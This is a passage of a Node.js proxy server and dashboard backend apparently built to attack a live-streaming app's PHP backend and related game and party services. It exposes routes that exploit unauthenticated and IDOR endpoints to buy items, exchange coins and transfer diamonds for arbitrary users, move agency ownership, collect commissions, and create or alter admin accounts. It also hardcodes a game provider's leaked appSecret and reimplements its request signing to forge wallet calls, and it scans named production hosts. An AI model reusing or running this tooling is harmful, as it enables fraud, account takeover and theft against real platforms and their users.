    return RANKING_CACHE.data;
  }
  const qs = new URLSearchParams({ action: 'board', page: String(page), limit: String(limit) });
  if (userId) qs.set('user_id', userId);
  if (eventKey) qs.set('event_key', eventKey);
  const r = await forward('/official_ranking_api.php?' + qs.toString(), { auth: 'none', timeout: 45000 });
  if (r.status !== 200 || !r.body || r.body.success !== true) {
    throw new Error((r.body && (r.body.message || r.body.status)) || ('HTTP ' + r.status));
  }
  RANKING_CACHE.at = Date.now();
  RANKING_CACHE.key = key;
  RANKING_CACHE.data = r.body;
  if (page === 1 && limit === 50) recordRankingSnapshot(r.body);
  return r.body;
}

async function rankingTime(eventKey = '') {
  const qs = new URLSearchParams({ action: 'time' });
  if (eventKey) qs.set('event_key', eventKey);
  const r = await forward('/official_ranking_api.php?' + qs.toString(), { auth: 'none', timeout: 20000 });
  return r.body;
}

async function rankingAgency(userId) {
  const r = await forward('/agency.php', {
    method: 'POST',
    form: { user_id: String(userId) },
    auth: 'static',
    timeout: 20000,
  });
  return r.body;
}

async function rankingMembers(agencyId) {
  const r = await forward('/agency_manager.php', {
    method: 'POST',
    form: { action: 'get_members', agency_id: String(agencyId) },
    auth: 'static',
    timeout: 20000,
  });
  return r.body;
}

async function rankingCommission(agencyId, userId) {
  const r = await forward('/agency_manager.php', {
    method: 'POST',
    form: {
      action: 'preview_agent_commission',
      agency_id: String(agencyId),
      user_id: String(userId),
    },
    auth: 'static',
    timeout: 20000,
  });
  return r.body;
}

// ---------- ranking snapshots + agency operations ----------
const RANKING_HISTORY_FILE = join(__dirname, '.ranking-history.json');
const AGENCY_OPS_LOG = join(__dirname, '.agency-ops.log');

function recordRankingSnapshot(data) {
  try {
    let hist = [];
    try { hist = JSON.parse(readFileSync(RANKING_HISTORY_FILE, 'utf8')); } catch {}
    if (!Array.isArray(hist)) hist = [];
    const last = hist[hist.length - 1];
    if (last && Date.now() - Number(last.at || 0) < 55000) return;
    const rows = (data.rankings || []).map(r => ({
      id: String(r.official_user_id || ''),
      name: String(r.official_name || ''),
      rank: Number(r.rank) || 0,
      eligible: Number(r.eligible_coins) || 0,
      tx: Number(r.tx_count) || 0,
      agencies: Number(r.agency_count) || 0,
      qualified: !!r.qualified,
      reward: !!r.reward_eligible,
    }));
    hist.push({
      at: Date.now(),
      eventKey: String((data.event && data.event.event_key) || ''),
      rows,
    });
    if (hist.length > 500) hist = hist.slice(-500);
    writeFileSync(RANKING_HISTORY_FILE, JSON.stringify(hist), { mode: 0o600 });
  } catch {}
}

function readRankingHistory(userId, limit = 50) {
  const id = String(userId || '').trim();
  if (!id) return [];
  try {
    const hist = JSON.parse(readFileSync(RANKING_HISTORY_FILE, 'utf8'));
    if (!Array.isArray(hist)) return [];
    const points = [];
    for (const snap of hist) {
      const row = (snap.rows || []).find(r => String(r.id) === id);
      if (!row) continue;
      points.push({
        at: snap.at,
        eventKey: snap.eventKey || '',
        rank: row.rank,
        eligible: row.eligible,
        tx: row.tx,
        agencies: row.agencies,
        qualified: row.qualified,
        reward: row.reward,
      });
    }
    return points.slice(-Math.max(1, Math.min(500, limit)));
  } catch {
    return [];
  }
}

function agencyLog(action, id, target, name, status, body) {
  try {
    const line = [
      new Date().toISOString(),
      action,
      id,
      target,
      name,
      status,
      JSON.stringify(body || {}).slice(0, 800),
    ].join(' | ');
    appendFileSync(AGENCY_OPS_LOG, line + '\n', { mode: 0o600 });
  } catch {}
}

function parseAgencyLines(text, withOwner) {
  return String(text || '')
    .split(/\r?\n/)
    .map(l => l.trim())
    .filter(Boolean)
    .slice(0, 100)
    .map(line => {
      const p = line.split('|').map(x => x.trim());
      if (withOwner) return { id: p[0] || '', owner: p[1] || '' };
      return { id: p[0] || '', name: p[1] || '', country: p[2] || '', logo_url: p[3] || '' };
    });
}

async function bulkMoveAgencies({ agencies, targetUserId, dryRun, changeCreator, newCreator }) {
  const target = String(targetUserId || '').trim();
  if (!/^\d{3,}$/.test(target)) throw new Error('targetUserId must be the internal numeric user id');
  const list = Array.isArray(agencies) ? agencies.slice(0, 100) : [];
  if (!list.length) throw new Error('No agencies supplied');

  const results = [];
  for (const a of list) {
    const id = String(a.id || '').trim();
    let name = String(a.name || '').trim();
    let country = String(a.country || '').trim();
    let logo = String(a.logo_url || '').trim();
    if (!id) {
      results.push({ id, ok: false, error: 'agency id required' });
      continue;
    }
    if (dryRun) {
      results.push({ id, name, target, dryRun: true });
      continue;
    }

    // The directory list has no logo. Read the agency before updating so an
    // ownership move does not blank the existing logo or country.
    if (!logo || !country || !name) {
      try {
        const d = await forward('/agency_manager.php', {
          method: 'POST', form: { action: 'get', agency_id: id }, auth: 'static', timeout: 15000,
        });
        const detail = (d.body && d.body.data) || {};
        name = name || String(detail.agency_name || '').trim();
        country = country || String(detail.country || '').trim();
        logo = logo || String(detail.logo_url || '').trim();
      } catch (e) {}
    }

    const dbDomain = domainKeyFor();
    if (!dbDomain) {
      results.push({ id, name, target, ok: false, error: 'no DB bridge mapped for ' + TARGET });
      continue;
    }
    let r;
    try {
      const payload = { agency_id: Number(id), user_id: Number(target) };
      if (changeCreator && newCreator) payload.bd_admin_id = Number(newCreator);
      r = await dbAdminCall(dbDomain, 'agency_move', payload);
    } catch (e) {
      results.push({ id, name, target, ok: false, error: e.message || String(e) });
      agencyLog('move-error', id, target, name, 0, { error: e.message || String(e) });
      continue;
    }
    const body = { before: r.before, after: r.after };
    results.push({
      id,
      name,
      target,
      status: r.status,
      ok: !!r.ok,
      message: r.ok ? 'owner ' + ((r.before || {}).user_id) + ' → ' + ((r.after || {}).user_id) : (r.error || ''),
      body,
    });
    agencyLog('move', id, target, name, r.status, body);
  }
  return { dryRun: !!dryRun, targetUserId: target, results };
}

async function bulkCollectAgencies({ agencies, dryRun }) {
  const list = Array.isArray(agencies) ? agencies.slice(0, 50) : [];
  if (!list.length) throw new Error('No agencies supplied');

  const results = [];
  for (const a of list) {
    const id = String(a.id || '').trim();
    const owner = String(a.owner || '').trim();
    if (!id || !owner) {
      results.push({ id, owner, ok: false, error: 'agency id and owner user_id required' });
      continue;
    }
    const action = dryRun ? 'preview_agent_commission' : 'collect_agent_commission';
    let r;
    try {
      r = await forward('/agency_manager.php', {
        method: 'POST',
        form: { action, agency_id: id, user_id: owner },
        auth: 'static',
        timeout: 20000,
      });
    } catch (e) {
      results.push({ id, owner, ok: false, error: e.message || String(e) });
      agencyLog(dryRun ? 'preview-error' : 'collect-error', id, owner, '', 0, { error: e.message || String(e) });
      continue;
    }
    const body = r.body || {};
    results.push({
      id,
      owner,
      dryRun: !!dryRun,
      status: r.status,
      ok: !!(body.status === 'success' || body.enabled),
      body,
    });
    agencyLog(dryRun ? 'preview-collect' : 'collect', id, owner, '', r.status, body);
  }
  return { dryRun: !!dryRun, results };
}

// ---------- game provider wallet (Hiveplay / duolefast) ----------
// The provider signs requests with an appSecret that ships inside the public
// game JavaScript and encrypts the payload with AES-128-ECB. These helpers
// reproduce that scheme so the console can demonstrate the flaw.
const GAME = {
  appId: 300000,
  appSecret: 'F3A79528C4C803C940E061F8EDB3F0C7',
  customKey: 'B805E08566288D0105F6F79297D1BF84',
  host: 'api2025.raintuzi88.com',
  basePath: '/v1/h5-game/',
};

function gameKey(g) {
  return Buffer.from(GAME.appSecret.substr(g, 16).toLowerCase(), 'utf8');
}
function gameSign(obj) {
  const keys = Object.keys(obj).filter(k => k !== 'appId' && k !== 'sign' && obj[k] !== null && obj[k] !== undefined && String(obj[k]).length > 0).sort();
  const kv = keys.map(k => k + '=' + (typeof obj[k] === 'object' ? JSON.stringify(obj[k]) : obj[k]));
  return crypto.createHash('md5').update('appid=' + obj.appId + '&' + kv.join('&') + '&appsecret=' + GAME.appSecret).digest('hex');
}
function gameEncrypt(obj) {
  const g = Math.floor(16 * Math.random());
  const plain = Buffer.from(Buffer.from(JSON.stringify(obj), 'utf8').toString('base64'), 'utf8');
  const c = crypto.createCipheriv('aes-128-ecb', gameKey(g), null);
  const v = Buffer.concat([c.update(plain), c.final()]).toString('base64');
  const ck = GAME.customKey;
  return { data: v + ck.slice(0, 6) + ('0' + g).slice(-2) + ck.slice(6, 21) + GAME.appId + ck.slice(21) };
}
function gameDecrypt(data) {
  const tail = 6 + 2 + 15 + String(GAME.appId).length + 11;
  const v = data.slice(0, data.length - tail);
  const g = parseInt(data.slice(data.length - (2 + 15 + String(GAME.appId).length + 11), data.length - (15 + String(GAME.appId).length + 11)), 10);
  const d = crypto.createDecipheriv('aes-128-ecb', gameKey(g), null);
  const plain = Buffer.concat([d.update(Buffer.from(v, 'base64')), d.final()]).toString('utf8');
  return { g, json: JSON.parse(Buffer.from(plain, 'base64').toString('utf8')) };
}
async function gameCall(api, payload) {
  const body = Object.assign({}, payload);
  body.appId = GAME.appId;
  body.sign = gameSign(body);
  const res = await fetch('https://' + GAME.host + GAME.basePath + api, {
    method: 'POST',
    headers: { 'content-type': 'application/json;charset=UTF-8', 'accept-language': 'en-US', 'user-agent': 'Mozilla/5.0' },
    body: JSON.stringify(gameEncrypt(body)),
  });
  const text = await res.text();
  let parsed = text; try { parsed = JSON.parse(text); } catch {}
  return { status: res.status, body: parsed };
}

const server = http.createServer(async (req, res) => {
  const send = (code, obj) => {
    res.writeHead(code, {
      'content-type': 'application/json',
      // CORS so the standalone dashboard.html (opened from file:// or another
      // origin) can reach this local proxy.
      'access-control-allow-origin': '*',
      'access-control-allow-methods': 'GET, POST, OPTIONS',
      'access-control-allow-headers': 'content-type, authorization, cookie',
    });
    if (req.method === 'OPTIONS') { res.end(); return; }
    res.end(typeof obj === 'string' ? obj : JSON.stringify(obj));
  };

  // Answer preflight before routing. The dashboard is opened from file://, so
  // its origin is "null" and every JSON POST is preceded by an OPTIONS request.
  // Route handlers answer unknown methods with 4xx, which would fail the
  // preflight check.
  if (req.method === 'OPTIONS') return send(200, {});

  const url = new URL(req.url, `http://localhost:${PORT}`);
  const route = url.pathname;

  if (route === '/healthz') {
    res.writeHead(200, { 'content-type': 'text/plain' });
    return res.end('ok');
  }

  // Browsers and Android home-screen shortcuts request these automatically.
  // Answering with 204 keeps them out of the console as 404 noise.
  if (route === '/favicon.ico' || route === '/apple-touch-icon.png' ||
      route === '/apple-touch-icon-precomposed.png' || route === '/robots.txt') {
    res.writeHead(204, { 'cache-control': 'public, max-age=86400' });
    return res.end();
  }

  if (route === '/favicon.svg') {
    const icon = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64">' +
      '<rect width="64" height="64" rx="14" fill="#2b1d16"/>' +
      '<path d="M32 9l6.6 15.2L54 25.8l-11.8 10.4L45.9 54 32 45.2 18.1 54l3.7-17.8L10 25.8l15.4-1.6z" fill="#f3c969"/></svg>';
    res.writeHead(200, { 'content-type': 'image/svg+xml', 'cache-control': 'public, max-age=86400' });
    return res.end(icon);
  }

  if (route === '/login') {
    if (req.method === 'GET') {
      res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store' });
      return res.end(loginPage('', ''));
    }
    if (req.method === 'POST') {
      const ip = (req.socket.remoteAddress || '') + '|' + (req.headers['x-forwarded-for'] || '');
      if (loginRateLimited(ip)) {
        res.writeHead(429, { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store' });
        return res.end(loginPage('Too many attempts. Wait 10 minutes and try again.', ''));
      }
      const raw = await readRaw(req);
      const form = new URLSearchParams(raw);
      const user = String(form.get('username') || '');
      const pass = String(form.get('password') || '');
      if (safeEq(user, AUTH_USER) && safeEq(pass, AUTH_PASS)) {
        res.writeHead(302, {
          'set-cookie': sessionCookie(req, makeSession(user), SESSION_TTL),
          location: '/',
          'cache-control': 'no-store',
        });
        return res.end();
      }
      res.writeHead(401, { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store' });
      return res.end(loginPage('Wrong username or password.', user.replace(/[<>&"]/g, '')));
    }
  }

  if (route === '/logout') {
    res.writeHead(302, {
      'set-cookie': sessionCookie(req, '', 0),
      location: '/login',
      'cache-control': 'no-store',
    });
    return res.end();
  }

  if (!readSession(req)) {
    if (route.startsWith('/api/')) return send(401, { error: 'unauthorized' });
    res.writeHead(302, { location: '/login', 'cache-control': 'no-store' });
    return res.end();
  }

  try {
    // ---------- static UI ----------
    const STATIC_FILES = { '/': 'index.html', '/index.html': 'index.html', '/blocks': 'index.html', '/ranking': 'index.html', '/history': 'index.html', '/app.css': 'app.css', '/app.js': 'app.js', '/dx.js': 'dx.js', '/game.js': 'game.js', '/coinseller.js': 'coinseller.js', '/account.js': 'account.js', '/giftws.js': 'giftws.js', '/agency.js': 'agency.js', '/friends.js': 'friends.js', '/chat.js': 'chat.js', '/chat.css': 'chat.css', '/nav.js': 'nav.js', '/picker.js': 'picker.js', '/rooms.js': 'rooms.js', '/reorg.js': 'reorg.js', '/subtabs.js': 'subtabs.js', '/roomlive.js': 'roomlive.js', '/fans.js': 'fans.js', '/leaderboard.js': 'leaderboard.js', '/myfans.js': 'myfans.js', '/credleak.js': 'credleak.js', '/blocks.js': 'blocks.js', '/giftsenders.js': 'giftsenders.js', '/ranking.js': 'ranking.js', '/history.js': 'history.js', '/giftcreator.js': 'giftcreator.js', '/dbadmin.js': 'dbadmin.js', '/records.js': 'records.js', '/gamerec.js': 'gamerec.js', '/visitoradmin.js': 'visitoradmin.js', '/gamewins.js': 'gamewins.js', '/adminops.js': 'adminops.js', '/apitest.js': 'apitest.js', '/awan.js': 'awan.js', '/awanops.js': 'awanops.js' };
    if (STATIC_FILES[route]) {
      const ext = route.endsWith('.css') ? 'text/css; charset=utf-8' : (route.endsWith('.js') ? 'text/javascript; charset=utf-8' : 'text/html; charset=utf-8');
      const file = await readFile(join(__dirname, 'public', STATIC_FILES[route]), 'utf8');
      res.writeHead(200, { 'content-type': ext, 'cache-control': 'no-store' });
      return res.end(req.method === 'HEAD' ? undefined : file);
    }

    // ---------- data ----------
    if (route === '/api/config') return send(200, { baseUrl: TARGET, domains: DOMAINS, domainKey: domainKeyFor(), domainKeys: DOMAIN_KEYS });

    if (route === '/api/users') {
      const q = url.searchParams;
      const qs = new URLSearchParams();
      for (const k of ['limit', 'offset', 'search', 'user_id']) if (q.get(k)) qs.set(k, q.get(k));
      const path = '/get_all_users.php' + (qs.toString() ? '?' + qs.toString() : '');
      const r = await forward(path, { auth: 'static' });
      return send(r.status, r.body);
    }

    if (route === '/api/mall') {
      const r = await forward('/mall_api.php', { auth: 'static' });
      return send(r.status, r.body);
    }

    // ---------- mall admin (mall_management.php — NO auth required) ----------
    if (route === '/api/mall-admin') {
      const b = await readBody(req);
      const form = { action: b.action, ...(b.fields || {}) };
      const r = await forward('/mall_management.php', { method: 'POST', form });
      return send(r.status, r.body);
    }

    // Raw image upload for mall items (the mall endpoint ignores file fields).
    if (route === '/api/upload/image') {
      if (req.method !== 'POST') return send(405, { ok: false, error: 'method not allowed' });
      const contentType = String(req.headers['content-type'] || '');
      if (!contentType.startsWith('multipart/form-data;')) {
        return send(415, { ok: false, error: 'multipart/form-data required' });
      }
      try {
        const raw = await readRawBuffer(req);
        if (!raw.length) return send(400, { ok: false, error: 'empty upload' });
        const r = await forward('/upload_image.php', {
          method: 'POST', raw, contentType, auth: 'none', timeout: 120000,
        });
        return send(r.status, r.body);
      } catch (e) {
        return send(400, { ok: false, error: e.message || String(e) });
      }
    }

    if (route === '/api/mall-admin/items') {
      const r = await forward('/mall_management.php', {
        method: 'POST',
        form: { action: 'get_all_items', limit: url.searchParams.get('limit') || '200' },
      });
      return send(r.status, r.body);
    }

    // ---------- room themes (custom_room_themes_api.php — NO auth required) ----------
    if (route === '/api/themes') {
      const r = await forward('/custom_room_themes_api.php?action=get_available_themes');
      return send(r.status, r.body);
    }

    if (route === '/api/theme-purchase') {
      const b = await readBody(req);
      const r = await forward('/custom_room_themes_api.php', {
        method: 'POST',
        form: { action: 'purchase_theme', user_id: b.user_id, theme_id: b.theme_id, room_id: b.room_id },
      });
      return send(r.status, r.body);
    }

    // ---------- item purchase / exchange (no auth, arbitrary user_id) ----------
    if (route === '/api/purchase-item') {
      const b = await readBody(req);
      const form = { user_id: b.user_id, item_id: b.item_id };
      if (b.days) form.days = b.days;
      const r = await forward('/purchase_item.php', { method: 'POST', form });
      return send(r.status, r.body);
    }

    if (route === '/api/exchange-diamond') {
      const b = await readBody(req);
      const r = await forward('/exchange_diamond_to_gold.php', {
        method: 'POST',
        form: { user_id: b.user_id, diamond_coins: b.diamond_coins },
      });
      return send(r.status, r.body);
    }

    // ---------- more IDOR reads ----------
    if (route === '/api/backpack') {
      const r = await forward(`/get_backpack.php?user_id=${url.searchParams.get('user_id')}`);
      return send(r.status, r.body);
    }

    if (route === '/api/visitors') {
      const r = await forward(`/profile_visitor_count.php?profile_user_id=${url.searchParams.get('user_id')}`);
      return send(r.status, r.body);
    }

    if (route === '/api/agencies') {
      const qs = new URLSearchParams();
      for (const k of ['user_id', 'admin_id', 'country', 'limit', 'offset', 'search']) {
        const v = url.searchParams.get(k);
        if (v) qs.set(k, v);
      }
      const r = await forward('/get_all_agencies.php' + (qs.toString() ? '?' + qs.toString() : ''), {
        method: 'GET', auth: 'static', timeout: 30000,
      });
      return send(r.status, r.body);
    }

    // ---------- API tester (authorized app testing) ----------
    if (route === '/api/awan/endpoints') {
      try {
        const raw = readFileSync(join(__dirname, '.awan-endpoints.json'), 'utf8');
        return send(200, JSON.parse(raw));
      } catch (e) {
        return send(200, { items: [], error: 'endpoint map not found' });
      }
    }

    if (route === '/api/awan/call') {
      const b = await readBody(req);
      const host = String(b.host || 'api.awanparty.com').toLowerCase();
      if (!['api.awanparty.com', 'api-2.awanparty.com'].includes(host)) return send(400, { ok: false, error: 'host not allowed' });
      const path = String(b.path || '');
      if (!/^\/[A-Za-z0-9._~!$&'()*+,;=:@%/-]{1,300}$/.test(path) || path.includes('..')) return send(400, { ok: false, error: 'invalid path' });
      const method = String(b.method || 'GET').toUpperCase();
      if (!['GET', 'POST', 'PUT', 'PATCH', 'DELETE'].includes(method)) return send(400, { ok: false, error: 'method not allowed' });
      const token = String(b.token || '').slice(0, 2048);
      const query = b.query && typeof b.query === 'object' ? b.query : {};
      const qs = new URLSearchParams();
      for (const [k, v] of Object.entries(query)) {
        if (/^[A-Za-z0-9_]{1,40}$/.test(k)) qs.set(k, String(v).slice(0, 200));
      }
      const h = {
        'user-agent': 'Dart/3.12 (dart:io)', 'req-zone': 'Asia/Karachi',
        'req-sys-origin': 'origin=AWANPARTY;originChild=AWANPARTY',
        'req-app-intel': 'version=1.1.6;build=30;model=SM-N960F;sysVersion=9;channel=Google',
        'req-lang': 'en', 'req-version': 'V2', 'req-client': 'Android', 'req-awanparty': 'true',
        accept: 'application/json',
      };
      if (token) h.authorization = 'Bearer ' + token;
      let payload;
      if (method !== 'GET') { h['content-type'] = 'application/json'; payload = JSON.stringify(b.body ?? {}); }
      const url = 'https://' + host + path + (qs.toString() ? '?' + qs.toString() : '');
      const ctrl = new AbortController();
      const timer = setTimeout(() => ctrl.abort(), 20000);
      try {
        const res = await fetch(url, { method, headers: h, body: payload, signal: ctrl.signal, redirect: 'manual' });
        const text = await res.text();
        let body; try { body = JSON.parse(text); } catch { body = text.slice(0, 20000); }
        return send(200, { ok: true, url, status: res.status, body, headers: { 'content-type': res.headers.get('content-type') } });
      } catch (e) {
        return send(200, { ok: false, url, error: e.name === 'AbortError' ? 'timeout' : String(e.message || e) });
      } finally { clearTimeout(timer); }
    }
    if (route === '/api/awan/scan') {
      const b = await readBody(req);
      const token = String(b.token || '').slice(0, 2048);
      const host = String(b.host || 'api.awanparty.com').toLowerCase();
      if (!['api.awanparty.com', 'api-2.awanparty.com'].includes(host)) return send(400, { ok: false, error: 'host not allowed' });
      const paths = (Array.isArray(b.paths) ? b.paths : []).map(p => String(p || '').trim()).filter(p => /^\/[A-Za-z0-9._~!$&'()*+,;=:@%/-]{1,300}$/.test(p) && !p.includes('..')).slice(0, 200);
      const results = new Array(paths.length).fill(null);
      let idx = 0;
      const worker = async () => {
        while (idx < paths.length) {
          const i = idx++;
          const p = paths[i];
          const h = {
            'user-agent': 'Dart/3.12 (dart:io)', 'req-zone': 'Asia/Karachi',
            'req-sys-origin': 'origin=AWANPARTY;originChild=AWANPARTY',
            'req-app-intel': 'version=1.1.6;build=30;model=SM-N960F;sysVersion=9;channel=Google',
            'req-lang': 'en', 'req-version': 'V2', 'req-client': 'Android', 'req-awanparty': 'true',
            accept: 'application/json',
          };
          if (token) h.authorization = 'Bearer ' + token;
          const ctrl = new AbortController();
          const timer = setTimeout(() => ctrl.abort(), 15000);
          try {
            const res = await fetch('https://' + host + p, { headers: h, signal: ctrl.signal });
            const text = await res.text();
            let d = null; try { d = JSON.parse(text); } catch {}
            results[i] = { path: p, status: res.status, code: d && d.errorCode, name: d && d.errorCodeName, error: d && d.errorMsg };
          } catch (e) {
            results[i] = { path: p, status: 0, error: e.name === 'AbortError' ? 'timeout' : String(e.message || e) };
          } finally { clearTimeout(timer); }
        }
      };
      await Promise.all([...Array(Math.min(6, paths.length))].map(worker));
      return send(200, { ok: true, results });
    }

    // ---------- DB admin bridge (tokens stay server-side) ----------
    if (route === '/api/dbadmin/status') {
      try {
        return send(200, { ok: true, domains: await dbAdminStatus() });
      } catch (e) {
        return send(500, { ok: false, error: e.message || String(e) });
      }
    }

    if (route === '/api/dbadmin/call') {
      if (req.method !== 'POST') return send(405, { ok: false, error: 'method not allowed' });
      const b = await readBody(req);
      const domain = String(b.domain || '').trim();
      const action = String(b.action || '').trim();
      if (!DB_ADMIN[domain]) return send(400, { ok: false, error: 'unknown domain' });
      if (!DB_ACTIONS.has(action)) return send(400, { ok: false, error: 'action not allowed' });
      const payload = (b.payload && typeof b.payload === 'object') ? { ...b.payload } : {};
      delete payload.action;
      try {
        const r = await dbAdminCall(domain, action, payload);
        return send(r.status || 200, r);
      } catch (e) {
        return send(502, { ok: false, error: e.message || String(e) });
      }
    }

    if (route === '/api/records/lookups' || route === '/api/records/preview' || route === '/api/records/apply' || route === '/api/records/rounds') {
      if (req.method !== 'POST') return send(405, { ok: false, error: 'method not allowed' });
      const b = await readBody(req);
      const domain = String(b.domain || '').trim();
      const conf = DB_ADMIN[domain];
      if (!conf) return send(400, { ok: false, error: 'unknown domain' });
      if (!conf.url || !conf.token) return send(400, { ok: false, error: conf.error || 'bridge not configured' });
      try {
        if (route === '/api/records/lookups') {
          const [gifts, games] = await Promise.all([
            recordTools.giftCatalog(domain),
            recordTools.gameCatalog(domain),
          ]);
          return send(200, { ok: true, domain, gifts, games, base: conf.base || '' });
        }
        if (route === '/api/records/rounds') {
          const list = await recordTools.rounds(domain, String(b.gameId || '').trim(), Number(b.limit || 60), Number(b.userId || 0));
          return send(200, { ok: true, domain, gameId: String(b.gameId || ''), rounds: list });
        }
        const spec = { ...(b.spec || {}), domain, baseUrl: conf.base || '' };
        const summary = await recordTools.run(String(b.tab || ''), spec, route === '/api/records/preview');
        if (route === '/api/records/apply' && spec.userId) {
          summary.api = await apiUser(domain, spec.userId);
        }
        return send(200, { ok: true, ...summary });
      } catch (e) {
        return send(400, { ok: false, error: e.message || String(e) });
      }
    }

    if (route === '/api/history/build' || route === '/api/history/preview') {
      if (req.method !== 'POST') return send(405, { ok: false, error: 'method not allowed' });
      const b = await readBody(req);
      const domain = String(b.domain || '').trim();
      const conf = DB_ADMIN[domain];
      if (!conf) return send(400, { ok: false, error: 'unknown domain' });
      if (!conf.url || !conf.token) return send(400, { ok: false, error: conf.error || 'bridge not configured' });
      const dryRun = route === '/api/history/preview' || !!b.dryRun;
      try {
        const summary = await historyBuilder.build({
          domain,
          baseUrl: conf.base || '',
          spec: b.spec || {},
          dryRun,
        });
        return send(200, { ok: true, ...summary });
      } catch (e) {
        return send(400, { ok: false, error: e.message || String(e) });
      }
    }

    if (route === '/api/admins') {
      // Panel staff accounts per domain. Hashing happens inside the domain's
      // own PHP bridge, so plain passwords never reach the database.
      if (req.method === 'GET') {
        const domain = String(url.searchParams.get('domain') || domainKeyFor()).trim();
        if (!DB_ADMIN[domain]) return send(400, { ok: false, error: 'unknown domain: ' + domain });
        try {
          const r = await dbAdminCall(domain, 'admins_list', {});
          return send(r.status || 200, r);
        } catch (e) {
          return send(502, { ok: false, error: e.message || String(e) });
        }
      }
      if (req.method !== 'POST') return send(405, { ok: false, error: 'method not allowed' });
      const b = await readBody(req);
      const domain = String(b.domain || '').trim();
      if (!DB_ADMIN[domain]) return send(400, { ok: false, error: 'unknown domain' });
      const op = String(b.op || '').trim();
      const action = { create: 'admin_create', password: 'admin_set_password', role: 'admin_set_role', delete: 'admin_delete' }[op];
      if (!action) return send(400, { ok: false, error: 'unknown op' });
      const actor = Number(b.admin_id);
      const payload = {
        ...(b.payload && typeof b.payload === 'object' ? b.payload : {}),
        admin_id: Number.isFinite(actor) && actor > 0 ? actor : 1,
      };
      try {
        const r = await dbAdminCall(domain, action, payload);
        return send(r.status || 200, r);
      } catch (e) {
        return send(502, { ok: false, error: e.message || String(e) });
      }
    }

    if (route === '/api/antiban-users') {
      const r = await forward('/admin_antiban_kick.php', {
        method: 'POST',
        form: { action: 'get_all_users', limit: url.searchParams.get('limit') || '2000' },
      });
      return send(r.status, r.body);
    }

    if (route === '/api/send-item') {
      const { user_id, item_id, days } = await readBody(req);
      if (!user_id || !item_id) return send(400, { error: 'user_id and item_id required' });
      const payload = { user_id, item_id };
      if (days !== undefined && days !== null && days !== '') payload.days = days;
      const r = await forward('/admin_send_item.php', { method: 'POST', body: payload });
      return send(r.status, r.body);
    }

    if (route === '/api/balance') {
      const id = url.searchParams.get('user_id');
      const r = await forward(`/User_Coins_Balance_API.php?user_id=${id}`, { auth: 'static' });
      return send(r.status, r.body);
    }

    if (route === '/api/transaction-history') {
      const id = String(url.searchParams.get('user_id') || '').trim();
      const type = String(url.searchParams.get('type') || 'all').trim();
      const safeType = ['all', 'sent', 'received'].includes(type) ? type : 'all';
      const page = Math.max(1, Math.min(10000, Math.trunc(Number(url.searchParams.get('page')) || 1)));
      const limit = Math.max(1, Math.min(100, Math.trunc(Number(url.searchParams.get('limit')) || 20)));
      const offset = Math.max(0, Math.trunc(Number(url.searchParams.get('offset')) || ((page - 1) * limit)));
      if (!id) return send(400, { status: 'error', message: 'user_id is required' });
      try {
        const r = await forward(
          `/TransactionHistoryApi.php?user_id=${encodeURIComponent(id)}&type=${safeType}&limit=${limit}&offset=${offset}`,
          { auth: 'static', timeout: 45000 }
        );
        let raw = r.raw || (typeof r.body === 'string' ? r.body : '');
        const comment = raw.indexOf('<!--');
        if (comment >= 0) raw = raw.slice(0, comment);
        let parsed = null;
        try { parsed = JSON.parse(raw.trim()); } catch {}
        if (parsed) return send(200, parsed);
        return send(r.status, {
          status: 'error',
          message: 'Transaction history parse failed',
          raw: raw.slice(0, 1000),
        });
      } catch (e) {
        return send(502, { status: 'error', message: e.message || String(e) });
      }
    }

    if (route === '/api/transfer') {
      const b = await readBody(req);
      const r = await forward('/transfer_diamonds_user_to_user.php', {
        method: 'POST', body: b, auth: 'static',
      });
      return send(r.status, r.body);
    }

    // ---------- gift senders: all users + gold balances (cached) ----------
    if (route === '/api/gift/senders') {
      const refresh = url.searchParams.get('refresh') === '1';
      const sellersOnly = url.searchParams.get('sellers') === '1';
      const limit = Math.max(0, Math.min(5000, Number(url.searchParams.get('limit')) || 0));
      if (refresh) {
        loadGiftSenders({ limit, force: true });
      } else if (sellersOnly) {
        enrichGiftSellers();
      } else if ((!GIFT_SENDERS.users.length || GIFT_SENDERS.base !== TARGET) && !GIFT_SENDERS.loading) {
        loadGiftSenders({ limit });
      }
      return send(200, giftSendersPayload());
    }

    if (route === '/api/gift/balance') {
      const id = String(url.searchParams.get('user_id') || '').trim();
      if (!id) return send(400, { ok: false, error: 'user_id is required' });
      try {
        const r = await forward('/User_Coins_Balance_API.php?user_id=' + encodeURIComponent(id), {
          auth: 'static',
          timeout: 15000,
        });
        const data = (r.body && r.body.data) || null;
        return send(r.status, {
          ok: r.status === 200 && !!data,
          userId: id,
          data,
          message: (r.body && r.body.message) || '',
        });
      } catch (e) {
        return send(502, { ok: false, error: e.message || String(e) });
      }
    }

    if (route === '/api/gift/room') {
      const roomId = String(url.searchParams.get('room_id') || '').trim();
      if (!/^\d+$/.test(roomId)) return send(400, { ok: false, error: 'room_id is required' });
      try {
        return send(200, { ok: true, roomId, ...(await giftRoomLookup(roomId)) });
      } catch (e) {
        return send(502, { ok: false, error: e.message || String(e) });
      }
    }

    // ---------- official ranking recon (read-only) ----------
    if (route === '/api/ranking/board') {
      const page = Math.max(1, Math.min(1000, Math.trunc(Number(url.searchParams.get('page')) || 1)));
      const limit = Math.max(1, Math.min(50, Math.trunc(Number(url.searchParams.get('limit')) || 50)));
      const userId = String(url.searchParams.get('user_id') || '').trim();
      const eventKey = String(url.searchParams.get('event_key') || '').trim();
      if (userId && !/^[A-Za-z0-9_-]{1,64}$/.test(userId)) return send(400, { ok: false, error: 'invalid user_id' });
      if (eventKey && !/^[A-Za-z0-9_]{1,64}$/.test(eventKey)) return send(400, { ok: false, error: 'invalid event_key' });
      try {
        const data = await rankingBoard({ page, limit, userId, eventKey, refresh: url.searchParams.get('refresh') === '1' });
        return send(200, { ok: true, data });
      } catch (e) {
        return send(502, { ok: false, error: e.message || String(e) });
      }
    }

    if (route === '/api/ranking/time') {
      const eventKey = String(url.searchParams.get('event_key') || '').trim();
      if (eventKey && !/^[A-Za-z0-9_]{1,64}$/.test(eventKey)) return send(400, { ok: false, error: 'invalid event_key' });
      try {
        return send(200, { ok: true, data: await rankingTime(eventKey) });
      } catch (e) {
        return send(502, { ok: false, error: e.message || String(e) });
      }
    }

    if (route === '/api/ranking/agency') {
      const userId = String(url.searchParams.get('user_id') || '').trim();
